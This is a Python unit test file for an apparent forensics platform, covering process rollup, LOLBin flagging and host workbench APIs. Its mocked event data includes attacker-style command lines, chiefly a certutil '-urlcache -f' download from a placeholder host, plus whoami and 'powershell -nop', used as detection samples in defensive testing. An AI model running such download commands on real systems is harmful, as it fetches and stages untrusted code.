"""Unit tests for HostProcess rollup, debounced sync task, workbench API, and FileVault host_summary."""

from __future__ import annotations

from datetime import datetime, timezone
from unittest.mock import MagicMock, patch

from django.contrib.auth import get_user_model
from django.core.cache import cache
from django.test import TestCase
from rest_framework.test import APIClient

from processor.host_processes import (
    _extract_cmdline,
    _normalize_proc_name_and_path,
    _ProcessCollector,
    compute_process_key,
    sync_host_processes,
)
from processor.models import (
    FileVaultFile,
    HostProcess,
    Organization,
    ProcessedFile,
    System,
)
from processor.tasks import _enqueue_host_process_sync

User = get_user_model()


class HostProcessNormalizationTest(TestCase):
    def test_extract_cmdline_handles_both_keys(self) -> None:
        self.assertEqual(_extract_cmdline({"cmd_line": "whoami /all"}), "whoami /all")
        self.assertEqual(_extract_cmdline({"command_line": "ipconfig"}), "ipconfig")
        self.assertEqual(_extract_cmdline({}, {"cmd_line": "from_unmapped"}), "from_unmapped")

    def test_normalize_strips_defender_prefix_and_placeholders(self) -> None:
        name, path = _normalize_proc_name_and_path(
            None, r"ENG:OFNPROCESSED:C:\Windows\System32\cmd.exe"
        )
        self.assertEqual(name, "cmd.exe")
        self.assertEqual(path, r"C:\Windows\System32\cmd.exe")
        self.assertEqual(_normalize_proc_name_and_path("unknown", ""), ("", ""))

    def test_collector_merges_pathless_into_path_bearing_row(self) -> None:
        col = _ProcessCollector()
        a = col.get_or_create(
            "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        )
        assert a is not None
        a.add_source_count("evtx", 3)
        a.execution_count = 3
        a.add_cmdline("powershell.exe -nop")

        b = col.get_or_create("POWERSHELL.EXE", "")
        assert b is not None
        b.add_source_count("prefetch", 2)
        b.execution_count = 5
        b.observe_time(datetime(2026, 2, 1, tzinfo=timezone.utc))

        merged = col.finalized()
        self.assertEqual(len(merged), 1)
        row = next(iter(merged.values()))
        self.assertEqual(row.name, "powershell.exe")
        self.assertEqual(row.path, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
        self.assertEqual(row.source_counts, {"evtx": 3, "prefetch": 2})
        self.assertEqual(row.execution_count, 8)
        self.assertEqual(row.command_lines, ["powershell.exe -nop"])


class HostProcessSyncAndApiTest(TestCase):
    def setUp(self) -> None:
        cache.clear()
        self.user = User.objects.create_user(
            username="analyst", email="analyst@example.com", password="pw", is_staff=True
        )
        self.org = Organization.objects.create(name="Test Org", folder_path="Test_Org")
        self.other_system = System.objects.create(
            organization=self.org, name="HOST-02", hostname="HOST-02", os="Windows"
        )
        self.system = System.objects.create(
            organization=self.org,
            name="HOST-01",
            hostname="HOST-01",
            os="Windows",
            status="Ready for Analysis",
        )
        self.client = APIClient()
        self.client.force_authenticate(user=self.user)

    def test_enqueue_host_process_sync_debounces(self) -> None:
        with patch("processor.tasks.sync_host_processes_task.delay") as mock_delay:
            first = _enqueue_host_process_sync(self.system.id)
            second = _enqueue_host_process_sync(self.system.id)
        self.assertTrue(first)
        self.assertFalse(second)
        mock_delay.assert_called_once_with(self.system.id)

    def test_sync_host_processes_normalizes_and_flags_lolbin(self) -> None:
        es = MagicMock()
        es.indices.exists.side_effect = lambda index: index in {"evtx-v2", "amcache", "mpenginedb"}

        def fake_search(*, index, body=None, size=None):
            if index == "evtx-v2":
                if body and "aggs" in body:
                    return {
                        "aggregations": {
                            "procs": {
                                "buckets": [
                                    {
                                        "key": {"name": "certutil.exe"},
                                        "doc_count": 1,
                                        "min_time": {"value": 1770000000000},
                                        "max_time": {"value": 1770000000000},
                                        "paths": {
                                            "buckets": [
                                                {
                                                    "key": r"C:\Windows\System32\certutil.exe",
                                                    "doc_count": 1,
                                                }
                                            ]
                                        },
                                        "users": {"buckets": [{"key": "alice", "doc_count": 1}]},
                                        "parents": {
                                            "buckets": [{"key": "cmd.exe", "doc_count": 1}]
                                        },
                                        "samples": {
                                            "hits": {
                                                "hits": [
                                                    {
                                                        "_source": {
                                                            "time": 1770000000000,
                                                            "activity_id": 1,
                                                            "process": {
                                                                "name": "certutil.exe",
                                                                "pid": 444,
                                                                "cmd_line": "certutil.exe -urlcache -f http://x/a",
                                                                "file": {
                                                                    "path": r"C:\Windows\System32\certutil.exe"
                                                                },
                                                                "parent_process": {
                                                                    "pid": 200,
                                                                    "name": "cmd.exe",
                                                                },
                                                            },
                                                            "actor": {
                                                                "user": {
                                                                    "name": "alice",
                                                                    "domain": "CORP",
                                                                }
                                                            },
                                                        }
                                                    }
                                                ]
                                            }
                                        },
                                    }
                                ]
                            }
                        }
                    }
                return {"hits": {"hits": []}}
            if index == "mpenginedb":
                return {
                    "hits": {
                        "hits": [
                            {
                                "_source": {
                                    "time": 1770000010000,
                                    "process": {
                                        "pid": 444,
                                        "cmd_line": "certutil.exe -verify",
                                        "file": {
                                            "name": "certutil.exe",
                                            "path": r"C:\Windows\System32\certutil.exe",
                                        },
                                    },
                                }
                            }
                        ]
                    }
                }
            if index == "amcache":
                return {
                    "hits": {
                        "hits": [
                            {
                                "_source": {
                                    "time": 1769990000000,
                                    "class_uid": 5007,
                                    "file": {
                                        "name": "certutil.exe",
                                        "path": r"C:\Windows\System32\certutil.exe",
                                        "company_name": "Microsoft Corporation",
                                        "hashes": [
                                            {
                                                "algorithm": "SHA-1",
                                                "algorithm_id": 2,
                                                "value": "a" * 40,
                                            }
                                        ],
                                    },
                                }
                            }
                        ]
                    }
                }
            return {"hits": {"hits": []}}

        es.search.side_effect = fake_search
        result = sync_host_processes(self.system, es=es)
        self.assertEqual(result["synced"], 1)
        row = HostProcess.objects.get(system=self.system, name="certutil.exe")
        self.assertTrue(row.is_lolbin)
        self.assertEqual(row.sha1, "a" * 40)
        self.assertEqual(row.publisher, "Microsoft Corporation")
        self.assertEqual(sorted(row.sources), ["amcache", "defender_mpenginedb", "evtx"])
        self.assertEqual(len(row.command_lines), 2)
        self.assertEqual(len(row.pid_instances), 2)

    def test_workbench_processes_and_filevault_host_summary_apis(self) -> None:
        ProcessedFile.objects.create(
            system=self.system,
            file_name="Security.evtx",
            file_path="evtx/Security.evtx",
            file_type="evtx",
            status="COMPLETED",
            records_processed=120,
        )
        HostProcess.objects.create(
            organization=self.org,
            system=self.system,
            process_key=compute_process_key("cmd.exe", r"C:\Windows\System32\cmd.exe"),
            name="cmd.exe",
            path=r"C:\Windows\System32\cmd.exe",
            sources=["evtx", "prefetch"],
            source_counts={"evtx": 2, "prefetch": 5},
            execution_count=7,
            command_lines=["cmd.exe /c whoami"],
            is_lolbin=True,
        )
        FileVaultFile.objects.create(
            system=self.system,
            filename="evil.ps1",
            source="4104",
            size=100,
        )
        FileVaultFile.objects.create(
            system=self.other_system,
            filename="other.bin",
            source="mft",
            size=200,
        )

        # Processes API
        proc_res = self.client.get(f"/api/systems/{self.system.id}/processes/?lolbin=1")
        self.assertEqual(proc_res.status_code, 200)
        self.assertEqual(proc_res.data["summary"]["total"], 1)
        self.assertEqual(proc_res.data["processes"][0]["name"], "cmd.exe")

        # Workbench API (mock ES so test runs without live cluster)
        with patch("processor.views_host_workbench._default_es_client") as mock_es:
            mock_es.return_value.indices.exists.return_value = False
            wb_res = self.client.get(f"/api/systems/{self.system.id}/workbench/")
        self.assertEqual(wb_res.status_code, 200)
        self.assertEqual(wb_res.data["kpis"]["processes_total"], 1)
        self.assertEqual(wb_res.data["kpis"]["filevault_total"], 1)
        self.assertEqual(wb_res.data["artifact_coverage"][0]["file_type"], "evtx")

        # FileVault host_summary stays host-scoped while summary stays org-wide
        fv_res = self.client.get(
            f"/api/organizations/{self.org.id}/filevault/files/?system_id={self.system.id}"
        )
        self.assertEqual(fv_res.status_code, 200)
        self.assertEqual(fv_res.data["summary"]["total_count"], 2)
        self.assertEqual(fv_res.data["host_summary"]["total_count"], 1)
        self.assertEqual(fv_res.data["host_summary"]["by_source"]["4104"], 1)
